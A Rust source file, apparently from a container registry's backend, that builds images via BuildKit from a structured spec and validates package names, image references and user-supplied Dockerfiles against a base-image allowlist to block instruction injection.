//! Server-side image builds from a structured spec.
//!
//! A user never hands us a Dockerfile. They describe what they want on top
//! of an allowlisted base image — apt, conda and pip packages, env vars,
//! labels, the user and working directory — and the server renders a
//! deterministic Containerfile from that spec, hands it to a BuildKit daemon
//! (`buildctl` against `AK_BUILDKIT_ADDR`, typically a rootless buildkitd
//! Deployment beside this backend), and has BuildKit push the result back
//! into this registry with a SLSA provenance attestation in `mode=max`, so
//! the exact Containerfile rides inside the image (`oci_inspect` shows it).
//!
//! The build runs as the requesting user: a short-lived API token is minted
//! for them and used as the push credential, then revoked, so repository
//! permissions apply to the push exactly as they would to `docker push`. It
//! keeps the repository restriction of the credential that started the build,
//! which also bounds the base images the build can pull from this registry.
//!
//! Configuration is read from the environment at request time (this keeps
//! the feature entirely opt-in and leaves `Config` untouched):
//!
//! - `AK_BUILDKIT_ADDR`            — buildkitd address (`tcp://buildkitd.image-builder.svc:1234`); unset = builds disabled
//! - `AK_IMAGE_BUILD_PUSH_REGISTRY` — how buildkitd reaches THIS registry (`artifact-keeper-backend.artifact-keeper.svc:8080`); unset = builds disabled
//! - `AK_IMAGE_BUILD_REGISTRY_INSECURE` — `true` when that address is plain HTTP (default `true` for a `:8080`-style in-cluster address)
//! - `AK_IMAGE_BUILD_BASE_ALLOWLIST` — comma-separated base image prefixes; empty = any base image. With one set, a build with user-written Dockerfile text needs buildkitd 0.11 or newer, which enforces the list (`source_policy`)
//! - `AK_IMAGE_BUILD_ALLOW_RUN`     — `true` lets a spec carry raw `RUN` lines (default `false`)
//! - `AK_IMAGE_BUILD_TIMEOUT_SECS`  — per-build wall clock (default 1800)
//! - `AK_IMAGE_BUILD_MAX_CONCURRENT` — concurrent builds this backend drives (default 2)
//! - `AK_BUILDCTL_PATH`             — the buildctl binary (default `buildctl`, on PATH in the backend image)
//! - `AK_IMAGE_BUILD_ADMIN_ONLY`     — `true` (the default) restricts building to administrators; `false` lets any user with write access on the repository build into it
//! - `AK_IMAGE_BUILD_PIP_INDEX_URL`  — a PyPI index every generated `pip install` uses (this instance's PyPI proxy, so package egress never leaves the registry); unset = pip's default

use std::collections::BTreeMap;
use std::path::Path;
use std::process::Stdio;
use std::sync::{Arc, OnceLock};
use std::time::Duration;

use base64::Engine;
use chrono::{DateTime, Utc};
use regex::Regex;
use serde::{Deserialize, Serialize};
use sqlx::PgPool;
use tokio::io::{AsyncBufReadExt, BufReader};
use tokio::sync::{mpsc, Semaphore};
use utoipa::ToSchema;
use uuid::Uuid;

use crate::error::{AppError, Result};
use crate::models::access_scope::AccessScope;
use crate::services::auth_service::AuthService;
use crate::services::repo_selector_service::{inherited_token_selector, store_token_selector};

pub const STATUS_QUEUED: &str = "queued";
pub const STATUS_RUNNING: &str = "running";
pub const STATUS_SUCCEEDED: &str = "succeeded";
pub const STATUS_FAILED: &str = "failed";

/// Log bytes kept per build; buildctl's plain progress for a large image is
/// tens of KiB, so this is generous without letting a runaway build fill
/// the table.
const MAX_LOG_BYTES: usize = 1 << 20;
/// The label the renderer stamps the spec into, so an inspected image says
/// what it was built from even without the provenance attestation.
pub const SPEC_LABEL: &str = "dev.artifact-keeper/build-spec";

// ---------------------------------------------------------------------------
// Spec
// ---------------------------------------------------------------------------

/// A package manager a spec may install with. The system managers run as
/// root in the final stage and need the spec to name the `user` the image
/// runs as afterwards; `pip` moves to a builder stage when `multistage` is
/// set; `conda` always installs in the final stage.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "lowercase")]
pub enum PackageManager {
    Apt,
    Dnf,
    Microdnf,
    Yum,
    Apk,
    #[default]
    Pip,
    Conda,
}

impl PackageManager {
    pub const ALL: [PackageManager; 7] = [
        PackageManager::Apt,
        PackageManager::Dnf,
        PackageManager::Microdnf,
        PackageManager::Yum,
        PackageManager::Apk,
        PackageManager::Pip,
        PackageManager::Conda,
    ];

    pub fn as_str(self) -> &'static str {
        match self {
            PackageManager::Apt => "apt",
            PackageManager::Dnf => "dnf",
            PackageManager::Microdnf => "microdnf",
            PackageManager::Yum => "yum",
            PackageManager::Apk => "apk",
            PackageManager::Pip => "pip",
            PackageManager::Conda => "conda",
        }
    }

    /// Distribution package managers: root, final stage, cleanup after.
    pub fn is_system(self) -> bool {
        matches!(
            self,
            PackageManager::Apt
                | PackageManager::Dnf
                | PackageManager::Microdnf
                | PackageManager::Yum
                | PackageManager::Apk
        )
    }
}

/// One install step: which manager, which packages, and for conda which
/// channels. Groups render in the order given.
#[derive(Debug, Clone, Default, Serialize, Deserialize, ToSchema, PartialEq, Eq)]
pub struct PackageGroup {
    pub manager: PackageManager,
    #[serde(default)]
    pub packages: Vec<String>,
    /// conda channels (`conda-forge`, `bioconda`); conda groups only.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub channels: Vec<String>,
}

/// What a user asks for. Either a structured spec (`base_image` plus
/// package groups, env, labels, user, workdir) or, when the instance allows
/// it, a whole `dockerfile` the server only checks and stamps.
#[derive(Debug, Clone, Default, Serialize, Deserialize, ToSchema, PartialEq, Eq)]
pub struct ImageBuildSpec {
    /// The image to build on (`python:3.12-slim`); must match the
    /// administrator's base allowlist when one is configured. Ignored when
    /// `dockerfile` is set (the images it names are checked instead).
    #[serde(default)]
    pub base_image: String,
    /// Install steps, rendered in order.
    #[serde(default)]
    pub packages: Vec<PackageGroup>,
    /// Build pip groups in a separate stage and copy only the installed
    /// packages into the final image, so build tooling and caches never ship.
    #[serde(default)]
    pub multistage: bool,
    /// A complete Dockerfile replacing the structured fields; accepted only
    /// when `AK_IMAGE_BUILD_ALLOW_DOCKERFILE=true`. Every image it names
    /// (`FROM`, `COPY --from=`, `RUN --mount=…,from=`) must match the base
    /// allowlist. It may contain `RUN` whatever `AK_IMAGE_BUILD_ALLOW_RUN`
    /// says. The spec label is appended so inspection still knows what the
    /// image came from.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dockerfile: Option<String>,
    /// Environment variables baked into the image.
    #[serde(default)]
    pub env: BTreeMap<String, String>,
    /// OCI labels baked into the image.
    #[serde(default)]
    pub labels: BTreeMap<String, String>,
    /// The user the image runs as (`app`, `1000`, `1000:100`). Required
    /// when any system package group is present (they install as root).
    #[serde(default)]
    pub user: Option<String>,
    /// Working directory the image starts in.
    #[serde(default)]
    pub workdir: Option<String>,
    /// Raw `RUN` lines added to a structured spec. Refused unless
    /// `AK_IMAGE_BUILD_ALLOW_RUN=true`.
    #[serde(default)]
    pub run: Vec<String>,
    // --- Legacy shorthand fields, still accepted (and folded into groups by
    // `groups()` in the order apt, conda, pip) so specs recorded before
    // package groups render byte-for-byte the same.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub apt: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub conda: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub conda_channels: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub pip: Vec<String>,
}

impl ImageBuildSpec {
    /// Whether this spec is a whole-Dockerfile override.
    pub fn is_dockerfile_override(&self) -> bool {
        self.dockerfile
            .as_deref()
            .map(|d| !d.trim().is_empty())
            .unwrap_or(false)
    }

    /// The install steps, legacy shorthand fields folded in first (apt,
    /// conda, pip — the order the legacy renderer used).
    pub fn groups(&self) -> Vec<PackageGroup> {
        let mut out = Vec::with_capacity(self.packages.len() + 3);
        if !self.apt.is_empty() {
            out.push(PackageGroup {
                manager: PackageManager::Apt,
                packages: self.apt.clone(),
                channels: vec![],
            });
        }
        if !self.conda.is_empty() {
            out.push(PackageGroup {
                manager: PackageManager::Conda,
                packages: self.conda.clone(),
                channels: self.conda_channels.clone(),
            });
        }
        if !self.pip.is_empty() {
            out.push(PackageGroup {
                manager: PackageManager::Pip,
                packages: self.pip.clone(),
                channels: vec![],
            });
        }
        out.extend(self.packages.iter().cloned());
        out
    }

    fn has_system_group(&self) -> bool {
        self.groups().iter().any(|g| g.manager.is_system())
    }
}

#[derive(Debug, Clone)]
pub struct ImageBuildSettings {
    pub buildkit_addr: Option<String>,
    pub buildctl_path: String,
    pub push_registry: Option<String>,
    pub registry_insecure: bool,
    pub base_allowlist: Vec<String>,
    pub allow_run: bool,
    /// Accept whole-Dockerfile specs (default false). This includes their
    /// `RUN` lines: `allow_run` governs structured specs only.
    pub allow_dockerfile: bool,
    pub timeout: Duration,
    pub max_concurrent: usize,
    /// Only administrators may build (default true).
    pub admin_only: bool,
    /// Index URL rendered into every `pip install`; None = pip's default.
    pub pip_index_url: Option<String>,
}

impl ImageBuildSettings {
    pub fn from_env() -> Self {
        let var = |k: &str| {
            std::env::var(k)
                .ok()
                .map(|v| v.trim().to_string())
                .filter(|v| !v.is_empty())
        };
        let truthy = |v: Option<String>, default: bool| {
            v.map(|s| matches!(s.to_ascii_lowercase().as_str(), "1" | "true" | "yes" | "on"))
                .unwrap_or(default)
        };
        let push_registry = var("AK_IMAGE_BUILD_PUSH_REGISTRY");
        let insecure_default = push_registry
            .as_deref()
            .map(|h| !h.starts_with("https://") && (h.contains(':') || h.starts_with("http://")))
            .unwrap_or(false);
        Self {
            buildkit_addr: var("AK_BUILDKIT_ADDR"),
            buildctl_path: var("AK_BUILDCTL_PATH").unwrap_or_else(|| "buildctl".to_string()),
            push_registry: push_registry.map(|h| {
                h.trim_start_matches("https://")
                    .trim_start_matches("http://")
                    .trim_end_matches('/')
                    .to_string()
            }),
            registry_insecure: truthy(var("AK_IMAGE_BUILD_REGISTRY_INSECURE"), insecure_default),
            base_allowlist: var("AK_IMAGE_BUILD_BASE_ALLOWLIST")
                .map(|s| {
                    s.split(',')
                        .map(|p| p.trim().to_string())
                        .filter(|p| !p.is_empty())
                        .collect()
                })
                .unwrap_or_default(),
            allow_run: truthy(var("AK_IMAGE_BUILD_ALLOW_RUN"), false),
            allow_dockerfile: truthy(var("AK_IMAGE_BUILD_ALLOW_DOCKERFILE"), false),
            timeout: Duration::from_secs(
                var("AK_IMAGE_BUILD_TIMEOUT_SECS")
                    .and_then(|v| v.parse().ok())
                    .unwrap_or(1800),
            ),
            max_concurrent: var("AK_IMAGE_BUILD_MAX_CONCURRENT")
                .and_then(|v| v.parse().ok())
                .filter(|n| *n > 0)
                .unwrap_or(2),
            admin_only: truthy(var("AK_IMAGE_BUILD_ADMIN_ONLY"), true),
            pip_index_url: var("AK_IMAGE_BUILD_PIP_INDEX_URL"),
        }
    }

    pub fn enabled(&self) -> bool {
        self.buildkit_addr.is_some() && self.push_registry.is_some()
    }

    /// Whether this caller may build on this instance.
    pub fn caller_may_build(&self, is_admin: bool) -> bool {
        !self.admin_only || is_admin
    }

    /// The managers a spec may use here, for the UI's dropdown.
    pub fn supported_managers(&self) -> Vec<&'static str> {
        PackageManager::ALL.iter().map(|m| m.as_str()).collect()
    }

    fn base_allowed(&self, image: &str) -> bool {
        self.base_allowlist.is_empty()
            || self
                .base_allowlist
                .iter()
                .any(|p| image.starts_with(p.as_str()))
    }
}

// ---------------------------------------------------------------------------
// Validation and rendering
// ---------------------------------------------------------------------------

fn re(cell: &'static OnceLock<Regex>, pattern: &str) -> &'static Regex {
    cell.get_or_init(|| Regex::new(pattern).expect("static regex"))
}

static IMAGE_REF_RE: OnceLock<Regex> = OnceLock::new();
static PIP_RE: OnceLock<Regex> = OnceLock::new();
static APT_RE: OnceLock<Regex> = OnceLock::new();
static RPM_RE: OnceLock<Regex> = OnceLock::new();
static APK_RE: OnceLock<Regex> = OnceLock::new();
static CONDA_RE: OnceLock<Regex> = OnceLock::new();
static CHANNEL_RE: OnceLock<Regex> = OnceLock::new();
static ENV_KEY_RE: OnceLock<Regex> = OnceLock::new();
static LABEL_KEY_RE: OnceLock<Regex> = OnceLock::new();
static USER_RE: OnceLock<Regex> = OnceLock::new();
static NAME_RE: OnceLock<Regex> = OnceLock::new();
static TAG_RE: OnceLock<Regex> = OnceLock::new();
static FROM_RE: OnceLock<Regex> = OnceLock::new();
static HEREDOC_RE: OnceLock<Regex> = OnceLock::new();
static SYNTAX_IMAGE_RE: OnceLock<Regex> = OnceLock::new();

fn image_ref_re() -> &'static Regex {
    re(
        &IMAGE_REF_RE,
        r"^[a-z0-9]+(?:[._-][a-z0-9]+)*(?::[0-9]+)?(?:/[a-z0-9]+(?:[._-][a-z0-9]+)*)*(?::[A-Za-z0-9_][A-Za-z0-9._-]{0,127})?(?:@sha256:[a-f0-9]{64})?$",
    )
}
fn pip_re() -> &'static Regex {
    re(
        &PIP_RE,
        // Blanks are spaces and tabs only, never `\s`: `\s` also matches line
        // terminators (\n, \r, VT, FF, NEL, U+2028), and a requirement is
        // written into a `RUN pip install` line, where a newline would start
        // a new Containerfile instruction (GHSA-59mx-6fq9-pp9p).
        r"^[A-Za-z0-9][A-Za-z0-9._-]*(?:\[[A-Za-z0-9._, \t-]+\])?(?:[ \t]*(?:===|==|~=|!=|<=|>=|<|>)[ \t]*[A-Za-z0-9._*+!-]+(?:[ \t]*,[ \t]*(?:===|==|~=|!=|<=|>=|<|>)[ \t]*[A-Za-z0-9._*+!-]+)*)?$",
    )
}
fn apt_re() -> &'static Regex {
    re(&APT_RE, r"^[a-z0-9][a-z0-9.+-]*(?:=[A-Za-z0-9.:~+-]+)?$")
}
/// dnf / microdnf / yum: `name`, `name-1.2`, `name-1.2-3.el9`, `name.x86_64`.
fn rpm_re() -> &'static Regex {
    re(
        &RPM_RE,
        r"^[A-Za-z0-9][A-Za-z0-9._+-]*(?:-[0-9][A-Za-z0-9._:~+-]*)?$",
    )
}
fn apk_re() -> &'static Regex {
    re(
        &APK_RE,
        r"^[a-z0-9][a-z0-9._+-]*(?:[=~<>]{1,2}[A-Za-z0-9._+-]+)?$",
    )
}
fn conda_re() -> &'static Regex {
    re(
        &CONDA_RE,
        r"^[A-Za-z0-9][A-Za-z0-9._-]*(?:(?:==|=|>=|<=|>|<|!=)[A-Za-z0-9._*|,<>=!]+)?$",
    )
}
fn channel_re() -> &'static Regex {
    re(&CHANNEL_RE, r"^[A-Za-z0-9][A-Za-z0-9._/-]*$")
}
fn env_key_re() -> &'static Regex {
    re(&ENV_KEY_RE, r"^[A-Za-z_][A-Za-z0-9_]*$")
}
fn label_key_re() -> &'static Regex {
    re(&LABEL_KEY_RE, r"^[A-Za-z0-9][A-Za-z0-9._/-]*$")
}
fn user_re() -> &'static Regex {
    re(
        &USER_RE,
        r"^[A-Za-z_][A-Za-z0-9_-]*(?::[A-Za-z0-9_-]+)?$|^[0-9]+(?::[0-9]+)?$",
    )
}
/// A repository path component (`team/app`), as the distribution spec allows.
pub fn image_name_re() -> &'static Regex {
    re(
        &NAME_RE,
        r"^[a-z0-9]+(?:(?:[._]|__|-+)[a-z0-9]+)*(?:/[a-z0-9]+(?:(?:[._]|__|-+)[a-z0-9]+)*)*$",
    )
}
pub fn tag_re() -> &'static Regex {
    re(&TAG_RE, r"^[A-Za-z0-9_][A-Za-z0-9._-]{0,127}$")
}
/// `FROM [--platform=…] <image> [AS <alias>]`, case-insensitive, per line.
fn from_re() -> &'static Regex {
    re(
        &FROM_RE,
        r"(?im)^\s*FROM\s+(?:--platform=\S+\s+)?(\S+)(?:\s+AS\s+(\S+))?\s*$",
    )
}
/// A heredoc marker in its plain form: `<<EOF`, `<<-EOF`, `<<"EOF"`, `3<<EOF`.
fn heredoc_re() -> &'static Regex {
    re(
        &HEREDOC_RE,
        r#"^[0-9]*<<(-?)(["']?)([A-Za-z0-9_]+)(["']?)$"#,
    )
}
/// Docker's own Dockerfile frontend, which rendered specs use too.
fn syntax_image_re() -> &'static Regex {
    re(
        &SYNTAX_IMAGE_RE,
        r"^(?:docker\.io/)?docker/dockerfile(?::[A-Za-z0-9_][A-Za-z0-9._-]*)?(?:@sha256:[a-f0-9]{64})?$",
    )
}

fn invalid(msg: impl Into<String>) -> AppError {
    AppError::Validation(msg.into())
}

/// Maximum Dockerfile override size.
const MAX_DOCKERFILE_BYTES: usize = 64 * 1024;
/// Maximum lines of a Dockerfile override that is checked against an
/// allowlist. [`dockerfile_images`] reads on from every line, so its cost
/// grows with the square of this.
const MAX_DOCKERFILE_LINES: usize = 4000;

/// The base images a Dockerfile override builds on: every `FROM` that does
/// not name an earlier stage's alias (and is not `scratch`). A quick read of
/// single lines, for when no allowlist has to be enforced; see
/// [`dockerfile_images`].
pub fn dockerfile_base_images(dockerfile: &str) -> Vec<String> {
    let mut aliases: Vec<String> = Vec::new();
    let mut bases = Vec::new();
    for cap in from_re().captures_iter(dockerfile) {
        let image = cap[1].to_string();
        let is_alias = aliases.iter().any(|a| a.eq_ignore_ascii_case(&image));
        if !is_alias && image != "scratch" {
            bases.push(image);
        }
        if let Some(alias) = cap.get(2) {
            aliases.push(alias.as_str().to_string());
        }
    }
    bases
}

/// Blanks inside a Dockerfile line, as BuildKit splits it.
fn is_blank(c: char) -> bool {
    matches!(c, ' ' | '\t' | '\r' | '\u{b}' | '\u{c}')
}

/// The instruction starting at `lines[start]` with its continuation lines
/// joined the way BuildKit joins them (blank and comment lines in between are
/// dropped), and the index of the line after it.
fn join_instruction(lines: &[&str], start: usize) -> (String, usize) {
    let mut joined = String::new();
    let mut next = start;
    while let Some(line) = lines.get(next) {
        next += 1;
        let text = line.trim();
        if next > start + 1 && (text.is_empty() || text.starts_with('#')) {
            continue;
        }
        match line.trim_end().strip_suffix('\\') {
            Some(head) => joined.push_str(head),
            None => {
                joined.push_str(line);
                break;
            }
        }
    }
    (joined, next)
}

/// Split an instruction into its keyword and the rest of the line.
fn split_keyword(instruction: &str) -> (&str, &str) {
    let instruction = instruction.trim();
    let (keyword, rest) = instruction
        .split_once(is_blank)
        .unwrap_or((instruction, ""));
    (keyword, rest.trim())
}

/// The `--name=value` flags in front of an instruction's arguments, and the
/// arguments. Quotes and backslashes are resolved as BuildKit resolves them,
/// so `--from="image"` and `--fr\om=image` both read `--from=image`.
fn split_flags(line: &str) -> (Vec<String>, &str) {
    let mut flags = Vec::new();
    let mut rest = line.trim_start();
    while rest.starts_with("--") {
        let mut flag = String::new();
        let mut quote: Option<char> = None;
        let mut end = rest.len();
        let mut chars = rest.char_indices();
        while let Some((at, c)) = chars.next() {
            if c == '\\' {
                flag.extend(chars.next().map(|(_, escaped)| escaped));
            } else if quote == Some(c) {
                quote = None;
            } else if quote.is_none() && (c == '"' || c == '\'') {
                quote = Some(c);
            } else if quote.is_none() && c.is_whitespace() {
                end = at;
                break;
            } else {
                flag.push(c);
            }
        }
        flags.push(flag);
        rest = rest[end..].trim_start();
    }
    (flags, rest)
}

/// The value of `flag` when it is `--<name>=<value>`.
fn flag_value<'a>(flag: &'a str, name: &str) -> Option<&'a str> {
    let (key, value) = flag.strip_prefix("--")?.split_once('=')?;
    key.eq_ignore_ascii_case(name).then_some(value)
}

/// The image and the stage name of a `FROM` instruction.
fn parse_from(instruction: &str) -> Option<(String, Option<String>)> {
    let (keyword, rest) = split_keyword(instruction);
    if !keyword.eq_ignore_ascii_case("FROM") {
        return None;
    }
    let (_, args) = split_flags(rest);
    let args: Vec<&str> = args.split(is_blank).filter(|a| !a.is_empty()).collect();
    // BuildKit refuses every other argument count.
    match args[..] {
        [image] => Some((image.to_string(), None)),
        [image, keyword, stage] if keyword.eq_ignore_ascii_case("AS") => {
            Some((image.to_string(), Some(stage.to_string())))
        }
        _ => None,
    }
}

/// How an image reference may name an earlier stage instead.
#[derive(Clone, Copy, PartialEq)]
enum StageRef {
    Never,
    Name,
    NameOrIndex,
}

/// The instruction behind any `ONBUILD`, and whether there was one.
fn strip_onbuild(mut instruction: &str) -> (&str, bool) {
    let mut onbuild = false;
    loop {
        let (keyword, rest) = split_keyword(instruction);
        if !keyword.eq_ignore_ascii_case("ONBUILD") {
            return (instruction, onbuild);
        }
        (instruction, onbuild) = (rest, true);
    }
}

/// What an instruction names as an image or an earlier stage: the base of a
/// `FROM`, `COPY --from=` and the `from=` of a `RUN --mount=`.
///
/// Non-ASCII text among the flags is refused. BuildKit reads flags byte by
/// byte, so part of such a character can end a flag there and not here.
fn image_sources(instruction: &str) -> Result<Vec<(String, StageRef)>> {
    let (instruction, onbuild) = strip_onbuild(instruction);
    let (keyword, rest) = split_keyword(instruction);
    let is = |name: &str| keyword.eq_ignore_ascii_case(name);
    if !(is("FROM") || is("COPY") || is("ADD") || is("RUN")) {
        return Ok(Vec::new());
    }
    let (flags, args) = split_flags(rest);
    if !rest[..rest.len() - args.len()].is_ascii() {
        return Err(invalid(format!(
            "the flags of a {} instruction contain a non-ASCII character",
            keyword.to_uppercase()
        )));
    }

    let mut sources: Vec<(String, StageRef)> = if is("FROM") {
        parse_from(instruction)
            .map(|(image, _)| (image, StageRef::Name))
            .into_iter()
            .collect()
    } else if is("RUN") {
        flags
            .iter()
            .filter_map(|flag| flag_value(flag, "mount"))
            // The value is one CSV record, in which a field may be quoted.
            .flat_map(|mount| mount.split(','))
            .filter_map(|field| field.split_once('='))
            .map(|(key, value)| (key.replace('"', ""), value.replace('"', "")))
            .filter(|(key, _)| key.trim().eq_ignore_ascii_case("from"))
            .map(|(_, from)| (from.trim().to_string(), StageRef::Name))
            .collect()
    } else {
        flags
            .iter()
            .filter_map(|flag| flag_value(flag, "from"))
            .map(|from| (from.to_string(), StageRef::NameOrIndex))
            .collect()
    };
    if onbuild {
        // The trigger runs in a later build that starts from this image, where
        // the stages of this file do not exist.
        for (_, stage_ref) in &mut sources {
            *stage_ref = StageRef::Never;
        }
    }
    Ok(sources)
}

/// A heredoc an instruction may open: the line that ends it and whether that
/// line may be indented with tabs. `None` when its end is not known.
type HeredocEnd = Option<(String, bool)>;

/// The heredocs an instruction opens, in order. Unless each `<<` is a marker
/// in its plain form, and the line has nothing BuildKit's shell lexer would
/// rewrite first (`$` or a backslash), the answer is one with an unknown end.
fn heredoc_ends(instruction: &str) -> Vec<HeredocEnd> {
    if !instruction.contains("<<") {
        return Vec::new();
    }
    if instruction.contains(['$', '\\']) {
        return vec![None];
    }
    instruction
        .split(is_blank)
        .filter(|word| word.contains("<<"))
        .map(|word| {
            let marker = heredoc_re().captures(word)?;
            (marker[2] == marker[4]).then(|| (marker[3].to_string(), &marker[1] == "-"))
        })
        .collect()
}

/// Every image a Dockerfile override makes BuildKit pull: each `FROM`,
/// `COPY --from=` and `RUN --mount=…,from=` that does not name an earlier stage
/// (and is not `scratch`).
///
/// This gives an early, readable error. What it misses, BuildKit refuses to
/// load: see `source_policy`.
///
/// The builder does not have BuildKit's parser, so where the two could read a
/// file differently this errs towards reporting an image. An image is looked
/// for on every line, inside heredocs and continued lines too. A stage name
/// only counts when its `FROM` is certainly an instruction, because a name
/// that is not a stage is pulled as an image.
pub fn dockerfile_images(dockerfile: &str) -> Result<Vec<String>> {
    let lines: Vec<&str> = dockerfile
        .trim_start_matches('\u{feff}')
        .split('\n')
        .collect();
    if lines.len() > MAX_DOCKERFILE_LINES {
        return Err(invalid(format!(
            "dockerfile has more than {MAX_DOCKERFILE_LINES} lines"
        )));
    }
    let mut images = Vec::new();
    let mut stages: Vec<Option<String>> = Vec::new();
    let mut open_heredocs: Vec<HeredocEnd> = Vec::new();
    // Lines before this one continue an instruction that was already read.
    let mut next_instruction = 0;

    for (i, line) in lines.iter().enumerate() {
        let text = line.trim();
        let is_code = !text.is_empty() && !text.starts_with('#');
        let (instruction, after) = if is_code {
            join_instruction(&lines, i)
        } else {
            (String::new(), i + 1)
        };

        for (image, stage_ref) in image_sources(&instruction)? {
            let named = || {
                stages
                    .iter()
                    .flatten()
                    .any(|stage| stage.eq_ignore_ascii_case(&image))
            };
            let numbered = || image.parse::<usize>().is_ok_and(|n| n < stages.len());
            let is_stage = match stage_ref {
                StageRef::Never => false,
                StageRef::Name => named(),
                StageRef::NameOrIndex => named() || numbered(),
            };
            if !is_stage && image != "scratch" {
                images.push(image);
            }
        }

        if i < next_instruction {
            continue;
        }
        if let Some(end) = open_heredocs.first() {
            // Exact, so a line that ends in `\r` closes nothing.
            let ends_here = end.as_ref().is_some_and(|(name, tabs)| {
                name == if *tabs {
                    line.trim_start_matches('\t')
                } else {
                    *line
                }
            });
            if ends_here {
                open_heredocs.remove(0);
            }
            continue;
        }
        next_instruction = after;
        open_heredocs = heredoc_ends(&instruction);
        if let Some((_, stage)) = parse_from(&instruction) {
            stages.push(stage);
        }
    }
    Ok(images)
}

/// Refuse parser directives that would make the image check meaningless: a
/// `syntax` frontend is an image that builds whatever it likes, and `escape`
/// changes which lines are joined.
fn check_directives(dockerfile: &str) -> Result<()> {
    let text = dockerfile.trim_start_matches('\u{feff}').trim_start();
    // BuildKit also reads `syntax` from a `//` comment and from a JSON file.
    if text.starts_with('{') {
        return Err(invalid("dockerfile must not be a JSON document"));
    }
    let header = text
        .split('\n')
        .map(str::trim)
        .take_while(|l| l.is_empty() || l.starts_with('#') || l.starts_with("//"));
    for line in header {
        let comment = line.trim_start_matches(['#', '/']);
        let Some((name, value)) = comment.split_once('=') else {
            continue;
        };
        let (name, value) = (name.trim(), value.trim());
        if name.eq_ignore_ascii_case("syntax") && !syntax_image_re().is_match(value) {
            return Err(invalid(format!(
                "syntax {value:?} is not allowed; only docker/dockerfile may be the frontend"
            )));
        }
        if name.eq_ignore_ascii_case("escape") && value != "\\" {
            return Err(invalid(
                "the escape directive is not allowed; continue lines with a backslash",
            ));
        }
    }
    Ok(())
}

fn validate_package(manager: PackageManager, p: &str) -> Result<()> {
    // Every package spec lands inside one Containerfile `RUN` line, so no
    // spec may carry a control character, whatever its manager's pattern
    // says (GHSA-59mx-6fq9-pp9p). The per-manager patterns below are the
    // primary check; this one does not depend on each of them getting it right.
    if p.chars().any(|c| c.is_control() && c != '\t') {
        return Err(invalid(format!(
            "{} package {p:?} contains a control character",
            manager.as_str()
        )));
    }
    let ok = match manager {
        PackageManager::Apt => apt_re().is_match(p),
        PackageManager::Dnf | PackageManager::Microdnf | PackageManager::Yum => {
            rpm_re().is_match(p)
        }
        PackageManager::Apk => apk_re().is_match(p),
        PackageManager::Pip => pip_re().is_match(p.trim()),
        PackageManager::Conda => conda_re().is_match(p),
    };
    if ok {
        Ok(())
    } else {
        let noun = if manager == PackageManager::Pip {
            "requirement"
        } else {
            "package"
        };
        Err(invalid(format!(
            "{} {noun} {p:?} is not a valid {} {noun} spec",
            manager.as_str(),
            manager.as_str()
        )))
    }
}

/// Refuse anything the renderer could not turn into a safe Containerfile
/// line, and anything the administrator's policy forbids. Returns warnings
/// worth showing next to the rendered file.
pub fn validate_spec(spec: &ImageBuildSpec, settings: &ImageBuildSettings) -> Result<Vec<String>> {
    let mut warnings = Vec::new();
    if spec.is_dockerfile_override() {
        if !settings.allow_dockerfile {
            return Err(invalid(
                "a Dockerfile override is not enabled on this instance (AK_IMAGE_BUILD_ALLOW_DOCKERFILE)",
            ));
        }
        let text = spec.dockerfile.as_deref().unwrap_or_default();
        if text.len() > MAX_DOCKERFILE_BYTES {
            return Err(invalid(format!(
                "dockerfile is larger than {MAX_DOCKERFILE_BYTES} bytes"
            )));
        }
        if text.contains('\0') {
            return Err(invalid("dockerfile must not contain NUL bytes"));
        }
        let images = if settings.base_allowlist.is_empty() {
            dockerfile_base_images(text)
        } else {
            check_directives(text)?;
            dockerfile_images(text)?
        };
        if images.is_empty() {
            return Err(invalid("dockerfile has no FROM instruction"));
        }
        for image in &images {
            if image.contains('$') {
                return Err(invalid(format!(
                    "image {image:?} uses a variable; name the image literally so it can be checked"
                )));
            }
            if !image_ref_re().is_match(image) {
                return Err(invalid(format!(
                    "image {image:?} is not a valid image reference"
                )));
            }
            if !settings.base_allowed(image) {
                return Err(invalid(format!(
                    "image {image:?} is neither an earlier stage nor under an allowed prefix ({})",
                    settings.base_allowlist.join(", ")
                )));
            }
        }
        if !spec.groups().is_empty() || !spec.env.is_empty() || !spec.run.is_empty() {
            warnings.push(
                "a Dockerfile override ignores the structured fields (packages, env, run)"
                    .to_string(),
            );
        }
        warnings.push(
            "a Dockerfile override is not reviewed by the builder; the scan gate is your check"
                .to_string(),
        );
        return Ok(warnings);
    }

    let base = spec.base_image.trim();
    if base.is_empty() {
        return Err(invalid("base_image is required"));
    }
    if !image_ref_re().is_match(base) {
        return Err(invalid(format!(
            "base_image {base:?} is not a valid image reference"
        )));
    }
    if !settings.base_allowed(base) {
        return Err(invalid(format!(
            "base_image {base:?} is not under an allowed prefix ({})",
            settings.base_allowlist.join(", ")
        )));
    }
    if !base.contains(':') && !base.contains('@') {
        warnings.push("base_image has no tag: `latest` is implied and moves under you".to_string());
    }
    let groups = spec.groups();
    for (i, g) in groups.iter().enumerate() {
        if g.packages.is_empty() {
            return Err(invalid(format!(
                "package group {} ({}) lists no packages",
                i + 1,
                g.manager.as_str()
            )));
        }
        for p in &g.packages {
            validate_package(g.manager, p)?;
            if g.manager == PackageManager::Pip && !p.contains("==") && !p.contains("===") {
                warnings.push(format!(
                    "pip requirement {p:?} is not pinned to an exact version"
                ));
            }
        }
        if !g.channels.is_empty() && g.manager != PackageManager::Conda {
            return Err(invalid(format!(
                "channels are only meaningful for conda (group {})",
                i + 1
            )));
        }
        for c in &g.channels {
            if !channel_re().is_match(c) {
                return Err(invalid(format!(
                    "conda channel {c:?} is not a valid channel name"
                )));
            }
        }
    }
    for (k, v) in &spec.env {
        if !env_key_re().is_match(k) {
            return Err(invalid(format!(
                "env name {k:?} is not a valid environment variable name"
            )));
        }
        if v.contains('\n') || v.contains('\r') {
            return Err(invalid(format!("env {k} must not contain a newline")));
        }
    }
    for (k, v) in &spec.labels {
        if !label_key_re().is_match(k) {
            return Err(invalid(format!("label {k:?} is not a valid label key")));
        }
        if v.contains('\n') || v.contains('\r') {
            return Err(invalid(format!("label {k} must not contain a newline")));
        }
